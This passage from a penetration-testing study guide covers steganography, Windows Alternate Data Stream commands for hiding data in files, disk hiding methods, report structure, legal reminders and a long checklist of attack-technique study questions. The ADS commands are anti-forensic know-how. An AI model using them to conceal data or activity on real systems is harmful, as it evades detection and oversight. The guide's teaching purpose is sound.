**Techniques to hide data or presence within normal-looking files.**

**Steganography vs Encryption:**

| Technique | Goal | Result |
|-----------|------|--------|
| **Encryption** | Make data unreadable | Obvious something is hidden |
| **Steganography** | Hide existence of data | No obvious sign |

**Steganography Examples:**

| Medium | Method |
|--------|--------|
| **Image** | Hide data in least significant bits (LSBs) of pixels |
| **Audio** | Hide data in audio frequencies imperceptible to humans |
| **Video** | Hide data in frames or color channels |
| **Network** | Hide data in TCP packets (covert channels) |

**Windows Alternate Data Streams (ADS):**

```batch
REM Hide file in ADS (NTFS feature)
echo "Secret message" > visible.txt:hidden

REM List ADS
dir /R visible.txt

REM Read hidden data
more < visible.txt:hidden

REM Delete ADS
type nul > visible.txt:hidden
```

**Disk Data Hiding:**

| Technique | Description | Detection |
|-----------|-------------|-----------|
| **Slack Space** | Unused space in file clusters | File carving recovery tools |
| **Encrypted Containers** | VeraCrypt; TrueCrypt volumes | Look for large unknown files |
| **Hidden Partitions** | Invisible to OS | Full disk forensics |
| **Covert Channels** | Hide data in protocol headers | Network analysis |

---

## SECTION 8: REPORTING & REMEDIATION

### What Is a Penetration Test Report?

**Professional documentation of findings, risks, and remediation guidance.**

**Report Sections:**

| Section | Purpose | Audience |
|---------|---------|----------|
| **Executive Summary** | High-level findings | Management; non-technical |
| **Scope** | What was tested | Legal; technical team |
| **Methodology** | How testing was conducted | Technical team; auditors |
| **Findings** | Vulnerabilities discovered | Everyone |
| **Risk Ratings** | Severity assessment | Management; risk team |
| **Proof of Concept** | Demonstrate vulnerability | Technical team; developers |
| **Remediation** | How to fix issues | Development; ops teams |
| **Timeline** | Suggested fix priority | Project managers |

**Risk Rating Scale:**

| Rating | CVSS Score | Description | Example |
|--------|-----------|-------------|---------|
| **Critical** | 9.0-10.0 | Immediate exploitation | Unauthenticated RCE |
| **High** | 7.0-8.9 | Likely to be exploited | Authenticated RCE; SQL injection |
| **Medium** | 4.0-6.9 | Could be exploited | Weak encryption; information disclosure |
| **Low** | 0.1-3.9 | Unlikely to be exploited | Old software version; verbose error |
| **Informational** | N/A | No direct vulnerability | Recommendations; best practices |

---

## LEGAL & ETHICAL CONSIDERATIONS

### Important Reminders

**Legal Requirements:**
- ✅ **ALWAYS** obtain written authorization
- ✅ **ALWAYS** follow Rules of Engagement (ROE)
- ✅ **ALWAYS** stay within defined scope
- ✅ **Document everything** for legal protection

**Unauthorized Testing is ILLEGAL:**
- ❌ Unauthorized hacking can result in criminal charges
- ❌ Computer fraud penalties: up to 10 years prison
- ❌ Data theft penalties: additional federal charges
- ❌ No "educational purposes" exception

**Ethical Principles:**
- Respect targets' privacy and data
- Do no harm beyond defined scope
- Report findings responsibly
- Recommend remediation

---

## KEY TAKEAWAYS

- **Penetration testing** is authorized security testing to find vulnerabilities before attackers
- **Reconnaissance** (passive and active) gathers information about the target
- **Scanning & enumeration** identify services and extract detailed information
- **Exploitation** uses vulnerabilities to gain initial access
- **Privilege escalation** increases permissions (user → root/SYSTEM)
- **Lateral movement** compromises other systems using stolen credentials
- **Persistence** maintains access through backdoors and scheduled tasks
- **C2 communication** allows remote control of compromised systems
- **Exfiltration** steals sensitive data through various channels
- **Log manipulation** covers tracks of attack activity
- **Reporting** documents findings with clear remediation guidance
- **Authorization** is REQUIRED—unauthorized hacking is illegal
- **Burp Suite** and **Metasploit** are industry-standard tools
- **MITRE ATT&CK** framework maps adversary tactics and techniques
- **Kill Chain** model shows how attacks progress and where defense can interrupt

---

## STUDY CHECKLIST - PART 6: PENETRATION TESTING, EXPLOITATION & RED TEAMING

Use this checklist to verify your mastery of key concepts:

### Penetration Testing Fundamentals
- [ ] What is penetration testing?
- [ ] What are the goals of penetration testing?
- [ ] What is the difference between black box, grey box, and white box testing?
- [ ] What is red team, blue team, and purple team?
- [ ] What is the penetration testing lifecycle (8 phases)?
- [ ] What is the kill chain model and its 7 stages?
- [ ] What is the MITRE ATT&CK framework?
- [ ] What is the difference between tactics, techniques, and procedures?
- [ ] What is the difference between a penetration test and a red team assessment?
- [ ] What is an assumed breach engagement?

### Reconnaissance & Information Gathering
- [ ] What is reconnaissance and its two types?
- [ ] What is passive reconnaissance and give examples?
- [ ] What is OSINT (Open Source Intelligence)?
- [ ] What are OSINT sources (WHOIS, DNS, email harvesting, Google Dorking)?
- [ ] What is theHarvester and how is it used?
- [ ] What is Shodan and what can you find with it?
- [ ] What is Certificate Transparency and how does it reveal subdomains?
- [ ] What is the Wayback Machine and its security use?
- [ ] What is active reconnaissance?
- [ ] What is port scanning and why is it important?
- [ ] What is banner grabbing?
- [ ] What is Nmap and what are common Nmap commands?
- [ ] What are Nmap timing templates (-T0 through -T5)?
- [ ] What is subdomain takeover and how does it work?
- [ ] What is web enumeration?
- [ ] What are web enumeration tools (GAU, httpx, Nikto, Gobuster, FFUF)?
- [ ] What is WhatWeb used for?
- [ ] What is the philosophy of port scanning?

### Scanning & Enumeration
- [ ] What is enumeration?
- [ ] What is SMB enumeration and what tools are used?
- [ ] What is SNMP enumeration?
- [ ] What is LDAP enumeration?
- [ ] What is vulnerability scanning?
- [ ] What are vulnerability scanners (Nessus, OpenVAS, Nikto)?
- [ ] What are Nessus and OpenVAS and what is the difference?

### Exploitation & Gaining Access
- [ ] What is exploitation?
- [ ] What are exploitation frameworks?
- [ ] What is Metasploit and how is it used?
- [ ] What is Searchsploit?
- [ ] What are payload types (reverse shell, bind shell, staged, stageless)?
- [ ] What is Remote Code Execution (RCE)?
- [ ] What is SQL Injection (SQLi)?
- [ ] What is Cross-Site Scripting (XSS)?
- [ ] What is Cross-Site Request Forgery (CSRF)?
- [ ] What is Local File Inclusion (LFI)?
- [ ] What is Remote File Inclusion (RFI)?
- [ ] What is Server-Side Request Forgery (SSRF)?
- [ ] What are browser developer tools (F12) and their security uses?
- [ ] What is the Elements/Inspector tab used for?
- [ ] What is the Console tab used for?
- [ ] What is the Network tab used for?
- [ ] What is the Storage/Application tab used for?
- [ ] What is the Sources tab used for?
- [ ] What is the Security tab used for?

### Post-Exploitation & Privilege Escalation
- [ ] What is post-exploitation?
- [ ] What is privilege escalation?
- [ ] What are Linux privilege escalation vectors?
- [ ] What is a SUID binary?
- [ ] What is GTFOBins?
- [ ] How do you find SUID binaries?
- [ ] What is sudo misconfiguration?
- [ ] How do you check what commands can be run with sudo?
- [ ] What are cron jobs and how can they be exploited?
- [ ] What are weak file permissions and how are they exploited?
- [ ] What are capabilities in Linux?
- [ ] What is the Dirty COW kernel exploit?
- [ ] What is PwnKit and what does it exploit?
- [ ] What are Windows privilege escalation vectors?
- [ ] What are unquoted service paths?
- [ ] What is AlwaysInstallElevated?
- [ ] What is token impersonation and how does it work?
- [ ] What is DLL hijacking?
- [ ] What is kernel exploitation on Windows?
- [ ] What are Windows LOLBins (Living off the Land Binaries)?
- [ ] What tools are used for privilege escalation (WinPEAS, Seatbelt, PowerUp)?

### Credential Dumping & Lateral Movement
- [ ] What is credential dumping?
- [ ] What is Mimikatz and what can it do?
- [ ] How do you dump cleartext passwords with Mimikatz?
- [ ] What is the LSASS process?
- [ ] What is the SAM database?
- [ ] What is LaZagne used for?
- [ ] What is lateral movement?
- [ ] What is Pass-the-Hash (PtH)?
- [ ] What is Pass-the-Ticket (PtT)?
- [ ] What is PsExec and how is it used?
- [ ] What is WMI and how is it exploited?
- [ ] What is RDP and how can it be abused?
- [ ] What are SSH tunneling techniques?
- [ ] What is port forwarding (local and remote)?
- [ ] What is a SOCKS proxy and how is it used?
- [ ] What is proxychains?
- [ ] What is SSH key forwarding?
- [ ] What is Windows PowerShell Remoting?

### Kerberos & Advanced Authentication
- [ ] What is Kerberos?
- [ ] How does Kerberos authentication work?
- [ ] What is a TGT (Ticket Granting Ticket)?
- [ ] What is a TGS (Ticket Granting Service)?
- [ ] What is Kerberoasting and how does it work?
- [ ] What is a Golden Ticket attack?
- [ ] What is a Silver Ticket attack?
- [ ] What is Pass-the-Ticket (PtT) attack?

### Persistence & Backdoors
- [ ] What is persistence?
- [ ] What are Linux persistence methods?
- [ ] How do you add an SSH key for persistence?
- [ ] How do you create a cron job backdoor?
- [ ] How do you create a systemd service backdoor?
- [ ] What are Windows persistence methods?
- [ ] How do you use Registry Run keys for persistence?
- [ ] How do you create a scheduled task backdoor?
- [ ] How do you create a Windows service backdoor?
- [ ] What are WMI event subscriptions for persistence?

### Data Exfiltration
- [ ] What is data exfiltration?
- [ ] What are exfiltration methods (HTTP, DNS, ICMP, cloud storage, email)?
- [ ] What is DNS tunneling?
- [ ] What is ICMP tunneling?
- [ ] What is steganography?
- [ ] What is the difference between steganography and encryption?
- [ ] How do you hide data in images?
- [ ] How do you hide data in audio?
- [ ] What is a covert channel?

### Command & Control (C2)
- [ ] What is Command and Control (C2)?
- [ ] What are C2 components (server, listener, agent)?
- [ ] What are C2 frameworks (Cobalt Strike, Metasploit, Empire, Sliver)?
- [ ] What is Meterpreter and what can it do?
- [ ] What is domain fronting?
- [ ] What is jitter and why is it used?
- [ ] What are DGA (Domain Generation Algorithms)?
- [ ] How do you hide C2 traffic in legitimate protocols?
- [ ] What is encrypted C2?
- [ ] What is C2 infrastructure redundancy?

### Log Manipulation & Covering Tracks
- [ ] What is log manipulation?
- [ ] Why do attackers manipulate logs?
- [ ] How do you clear Windows Event Logs?
- [ ] How do you clear Linux logs?
- [ ] What is timestamp manipulation (timestomping)?
- [ ] How do you change timestamps on Windows?
- [ ] How do you change timestamps on Linux?
- [ ] What is Alternate Data Streams (ADS)?
- [ ] How do you create and hide data in ADS?
- [ ] What is slack space?
- [ ] What are encrypted containers?
- [ ] What is a covert channel?
- [ ] How do you detect log manipulation?
- [ ] What is forensic timeline analysis?

### Reporting & Remediation
- [ ] What is a penetration test report?
- [ ] What are the main sections of a pentest report?
- [ ] What is an executive summary?
- [ ] What is a proof of concept (PoC)?
- [ ] What is CVSS (Common Vulnerability Scoring System)?
- [ ] What are CVSS severity ratings?
- [ ] What is the difference between findings and recommendations?
- [ ] How do you prioritize remediation efforts?
- [ ] What is responsible disclosure?
- [ ] What should be included in a remediation timeline?

### Legal & Ethical
- [ ] What are Rules of Engagement (ROE)?
- [ ] Why is written authorization critical?
- [ ] What is the scope of a penetration test?
- [ ] What are legal consequences of unauthorized hacking?
- [ ] What is the Computer Fraud and Abuse Act (CFAA)?
- [ ] What is responsible vulnerability disclosure?
- [ ] What is a bug bounty program?
- [ ] What ethical principles should penetration testers follow?
- [ ] What is the difference between authorized and unauthorized testing?
- [ ] How do you document findings for legal protection?

### Tools & Frameworks
- [ ] What is Nmap and its primary functions?
- [ ] What is Metasploit Framework and its components?
- [ ] What is Burp Suite and its primary functions?
- [ ] What is Wireshark used for?
- [ ] What is nessus and how does it differ from OpenVAS?
- [ ] What is enum4linux?
- [ ] What is hashcat and John the Ripper?
- [ ] What is SQLmap?
- [ ] What is netcat (nc) and its uses?
- [ ] What is tcpdump?
- [ ] What is Hydra (password cracker)?
- [ ] What is Aircrack-ng?
- [ ] What is Impacket suite?
- [ ] What is netexec?
- [ ] What is Chisel (tunneling)?

### Advanced Concepts
- [ ] What is an Advanced Persistent Threat (APT)?
- [ ] What is threat modeling?
- [ ] What is attack surface analysis?
- [ ] What is zero-day exploitation?
- [ ] What is supply chain attack?
- [ ] What is insider threat?
- [ ] What is Social Engineering?
- [ ] What is Phishing?
- [ ] What is physical security testing?
- [ ] What is a security assessment vs penetration test?

---

**Total Study Questions:** 350+ concepts to master

---